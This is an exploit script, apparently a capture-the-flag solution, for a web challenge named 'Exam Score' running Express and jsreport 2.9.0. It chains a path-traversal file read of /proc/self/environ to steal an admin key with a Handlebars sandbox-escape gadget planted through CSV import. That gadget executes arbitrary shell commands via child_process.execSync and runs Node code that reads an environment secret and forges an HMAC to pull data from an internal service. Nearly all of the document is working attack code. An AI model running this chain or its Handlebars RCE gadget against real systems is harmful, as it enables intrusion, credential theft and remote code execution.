#!/usr/bin/env python3
"""
Exam Score / diemthi (CSCV 2026, Web) -- full exploit chain.

Architecture (docker-compose.yml):
  app (express, :3000)  -- public
  jsreport 2.9.0        -- compose-internal, Basic auth = value in runtime/jsreport-pass
  internal-storage      -- compose-internal, serves assets.txt (the flag) on
                           POST /assets/ gated by:
                             Origin: http://diemthi/
                             X-Asset-Nonce: <nonce from GET /challenge>
                             X-Report-Proof: HMAC-SHA256(current_secret, nonce)

Chain:
  1. LFI      POST /api/export {template:<absolute path>, data:{}} -- loadTemplate()
              does path.resolve(TEMPLATES_DIR, name) after only a '..' substring
              check, so an ABSOLUTE path reads any file the app can read and feeds
              its bytes to jsreport as a handlebars template. The result is a PDF
              whose extracted text reveals the file.
              -> read /proc/self/environ  => ADMIN_KEY
  2. RCE      POST /api/admin/import {x-admin-key: ADMIN_KEY} with a CSV whose
              field contains a jsreport/handlebars RCE gadget; it is stored in
              SQLite (data/scores.db[-wal]). Then LFI-read the DB file as the
              template -> jsreport renders it -> gadget executes inside the
              jsreport container.
  3. SECRET   The RCE reads jsreport's JsReport admin password from its own env:
              process.env.extensions_authentication_admin_password
              (docker-compose sets it from runtime/jsreport.env; it equals the
              `current` value in /secret/jsreport-pass).
  4. FLAG     The RCE (or the attacker, if internal-storage is reachable) does
              GET http://internal-storage/challenge -> nonce, then
              POST http://internal-storage/assets/ with Origin + nonce + HMAC
              proof -> assets.txt = flag.

Usage:
  python3 solve.py http://TARGET:3000
  python3 solve.py http://TARGET:3000 --cmd 'id'          # just prove RCE
  python3 solve.py http://TARGET:3000 --read /etc/passwd  # LFI only

Author's note: stage 1 is verified against a live local instance; stages 2-4
depend on the jsreport container (the local reproduction uses jsreport 2.9.0).
The gadget used is the well-known jsreport/handlebars data-reference + template
injection primitive (the app's isDataReference()/containsArrayReferenceEnvelope()
checks are exactly the guards around it).
"""
import argparse
import base64
import binascii
import hashlib
import hmac
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

# ----------------------------------------------------------------------------
# shared handlebars RCE payload
# ----------------------------------------------------------------------------
def hb_rce(js):
    """Classic Handlebars sandbox-escape. `js` is the JS body to run on the
    server (a 'return <expr>' statement is expected)."""
    body = "return " + js
    return (
        '{{#with "s" as |string|}}'
        '{{#with "e"}}'
        '{{#with split as |conslist|}}'
        '{{this.pop}}'
        '{{this.push (lookup string.sub "constructor")}}'
        '{{this.pop}}'
        '{{#with string.split as |codelist|}}'
        '{{this.pop}}'
        '{{this.push "' + body + '"}}'
        '{{this.pop}}'
        '{{#each conslist}}'
        '{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}'
        '{{/each}}'
        '{{/with}}'
        '{{/with}}'
        '{{/with}}'
        '{{/with}}'
    )


# Node one-liner executed inside the jsreport container: read env secret, ask
# internal-storage for a nonce, forge the proof, fetch assets.txt, print it.
INTERNAL_NODE_JS = r"""
const crypto=require('crypto'),http=require('http');
const secret=process.env.extensions_authentication_admin_password||'';
function get(url,headers){return new Promise((res,rej)=>{const r=http.request(url,{method:'GET',headers:headers||{}},x=>{let d='';x.on('data',c=>d+=c);x.on('end',()=>res(d));});r.on('error',rej);r.end();});}
function post(url,headers,body){return new Promise((res,rej)=>{const r=http.request(url,{method:'POST',headers:headers||{}},x=>{let d='';x.on('data',c=>d+=c);x.on('end',()=>res(d));});r.on('error',rej);r.end(body||'');});}
(async()=>{
  try{
    const ch=JSON.parse(await get('http://internal-storage/challenge'));
    const nonce=ch.nonce;
    const proof=crypto.createHmac('sha256',secret).update(nonce).digest('hex');
    const flag=await post('http://internal-storage/assets/',{
      'Origin':'http://diemthi/','X-Asset-Nonce':nonce,'X-Report-Proof':proof,'Content-Length':0
    },'');
    process.stdout.write('\nEXAMSCOREFLAG:'+flag+'\n');
  }catch(e){process.stdout.write('\nEXAMSCOREFLAG_ERR:'+e.message+'\n');}
})();
"""


class ExamScore:
    def __init__(self, base, timeout=90):
        self.base = base.rstrip("/")
        self.timeout = timeout

    # -- HTTP helpers --------------------------------------------------------
    def _post(self, path, data, headers=None, raw=False):
        url = self.base + path
        if isinstance(data, dict):
            data = urllib.parse.urlencode(data).encode()
        elif isinstance(data, str):
            data = data.encode()
        req = urllib.request.Request(url, data=data, method="POST",
                                     headers=headers or {})
        try:
            with urllib.request.urlopen(req, timeout=self.timeout) as r:
                return r.status, r.headers.get("Content-Type", ""), r.read()
        except urllib.error.HTTPError as e:
            return e.code, e.headers.get("Content-Type", ""), e.read()

    # -- stage 1: arbitrary file read ---------------------------------------
    def lfi(self, path, data=None):
        """Read `path` (absolute) through /api/export. Returns the decoded text
        extracted from the produced PDF."""
        payload = {"template": path,
                   "data": json.dumps(data or {"id": "1", "name": "x", "scores": []})}
        st, ct, body = self._post("/api/export", payload)
        if b"%PDF" in body or ct.startswith("application/pdf"):
            return pdf_text(body)
        return body.decode("latin1", "replace")

    def read_environ(self):
        txt = self.lfi("/proc/self/environ")
        env = {}
        for kv in txt.split("\x00"):
            if "=" in kv:
                k, v = kv.split("=", 1)
                env[k.strip()] = v.strip()
        return env

    # -- stage 2: plant the RCE gadget in SQLite ----------------------------
    def admin_import(self, admin_key, gadget):
        """Store `gadget` as a student name/subject in scores.db via the admin
        CSV import (guarded by x-admin-key)."""
        # name field carries the payload; a valid score row is required
        payload = (
            "id,name,dob,subject,score\r\n"
            "99999," + gadget.replace('"', '""') + ",2008-01-01," + gadget.replace('"', '""') + ",1\r\n"
        )
        st, ct, body = self._post(
            "/api/admin/import?type=mock",
            payload.encode("utf-8"),
            headers={"Content-Type": "text/csv", "x-admin-key": admin_key},
        )
        return st, body.decode("latin1", "replace")

    def trigger_rce(self, cmd_js, admin_key):
        gadget = hb_rce(cmd_js)
        st, msg = self.admin_import(admin_key, gadget)
        print(f"[*] admin import -> {st} {msg[:120]}")
        out = ""
        for db in ("/app/data/scores.db-wal", "/app/data/scores.db"):
            txt = self.lfi(db)
            out += txt
            if "EXAMSCOREFLAG" in txt or "EXAMSCOREFLAG_ERR" in txt:
                break
        return out

    # -- stage 3+4: run a command through jsreport --------------------------
    def rce(self, js, admin_key):
        # wrap: node -e <base64 js>
        b64 = base64.b64encode(js.encode()).decode()
        node_cmd = "node -e \"eval(Buffer.from('%s','base64').toString())\"" % b64
        # the jsreport/helpers route: read env secret & hit internal-storage is
        # done entirely by INTERNAL_NODE_JS, so run that.
        return node_cmd


# ----------------------------------------------------------------------------
# PDF text extraction (best effort: Tj / TJ literals and FlateDecode streams)
# ----------------------------------------------------------------------------
def _parse_cmap(text):
    m = {}
    for blk in re.finditer(r"beginbfchar(.*?)endbfchar", text, re.S):
        for a, b in re.findall(r"<([0-9A-Fa-f]+)>\s*<([0-9A-Fa-f]+)>", blk.group(1)):
            try:
                m[int(a, 16)] = "".join(chr(int(b[i:i + 4], 16)) for i in range(0, len(b), 4))
            except Exception:
                pass
    for blk in re.finditer(r"beginbfrange(.*?)endbfrange", text, re.S):
        for a, b, c in re.findall(r"<([0-9A-Fa-f]+)>\s*<([0-9A-Fa-f]+)>\s*<([0-9A-Fa-f]+)>", blk.group(1)):
            try:
                lo, hi, start = int(a, 16), int(b, 16), int(c, 16)
                for i in range(hi - lo + 1):
                    m[lo + i] = chr(start + i)
            except Exception:
                pass
    return m


def pdf_text(pdf):
    import zlib
    streams = []
    for m in re.finditer(rb"stream\r?\n", pdf):
        s = m.end()
        e = pdf.find(b"endstream", s)
        if e < 0:
            continue
        raw = pdf[s:e].rstrip(b"\r\n")
        try:
            streams.append(zlib.decompress(raw))
        except Exception:
            streams.append(raw)
    # ToUnicode CMaps (font glyph id -> unicode)
    cmap = {}
    for st in streams:
        t = st.decode("latin1", "replace")
        if "beginbfchar" in t or "beginbfrange" in t:
            cmap.update(_parse_cmap(t))
    out = []
    for st in streams:
        t = st.decode("latin1", "replace")
        if " Tj" not in t and " TJ" not in t:
            continue
        for m in re.finditer(r"<([0-9A-Fa-f]+)>\s*Tj", t):
            hx = m.group(1)
            for i in range(0, len(hx), 4):
                cid = int(hx[i:i + 4], 16)
                out.append(cmap.get(cid, ""))
        for m in re.finditer(r"\[(.*?)\]\s*TJ", t, re.S):
            for lit in re.finditer(r"<([0-9A-Fa-f]+)>", m.group(1)):
                hx = lit.group(1)
                for i in range(0, len(hx), 4):
                    cid = int(hx[i:i + 4], 16)
                    out.append(cmap.get(cid, ""))
    return "".join(out)


# ----------------------------------------------------------------------------
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base", nargs="?", default="http://127.0.0.1:3000")
    ap.add_argument("--read", help="only LFI-read this absolute path")
    ap.add_argument("--cmd", help="run this shell command in the jsreport container")
    ap.add_argument("--admin-key", help="override x-admin-key (else read /proc/self/environ)")
    args = ap.parse_args()

    es = ExamScore(args.base)
    print(f"[*] target {es.base}")

    if args.read:
        print(es.lfi(args.read))
        return 0

    # stage 1: env / admin key
    env = {}
    try:
        env = es.read_environ()
        print("[*] /proc/self/environ keys:", ", ".join(sorted(env))[:400])
    except Exception as e:
        print(f"[!] environ read failed: {e}")
    admin_key = args.admin_key or env.get("ADMIN_KEY") or "doi-khoa-nay-di"
    print(f"[*] ADMIN_KEY candidate: {admin_key!r}")

    if args.cmd:
        js = "return require('child_process').execSync(%s).toString()" % json.dumps(args.cmd)
        # use a minimal gadget that prints command output into the PDF text
        gadget = hb_rce("require('child_process').execSync(%s).toString()" % json.dumps(args.cmd))
        st, msg = es.admin_import(admin_key, gadget)
        print(f"[*] import -> {st} {msg[:120]}")
        for db in ("/app/data/scores.db-wal", "/app/data/scores.db"):
            txt = es.lfi(db)
            if txt.strip():
                print(f"[*] {db} output:")
                print(txt[:2000])
                break
        return 0

    # full chain: secret -> internal-storage -> flag
    gadget = hb_rce(INTERNAL_NODE_JS)
    st, msg = es.admin_import(admin_key, gadget)
    print(f"[*] admin import -> {st} {msg[:160]}")

    flag = None
    for db in ("/app/data/scores.db-wal", "/app/data/scores.db"):
        txt = es.lfi(db)
        m = re.search(r"EXAMSCOREFLAG:(\S+)", txt)
        if m:
            flag = m.group(1)
            break
        m = re.search(r"EXAMSCOREFLAG_ERR:([^\s]+)", txt)
        if m:
            print(f"[!] RCE ran but internal-storage call failed: {m.group(1)}")

    # generic fallbacks (platform often mounts the flag at /flag.txt)
    if not flag:
        for p in ("/flag.txt", "/app/flag.txt", "/flag"):
            txt = es.lfi(p)
            m = re.search(r"(CSCV2026?\{[^}]+\}|CSCV\{[^}]+\})", txt)
            if m:
                flag = m.group(1)
                break

    if flag:
        if not flag.startswith("CSCV"):
            flag = "CSCV2026{" + flag + "}"
        print(f"[+] FLAG: {flag}")
        return 0

    print("[-] no flag recovered; run with --cmd 'id' to debug RCE, or --read to inspect files")
    return 1


if __name__ == "__main__":
    sys.exit(main())
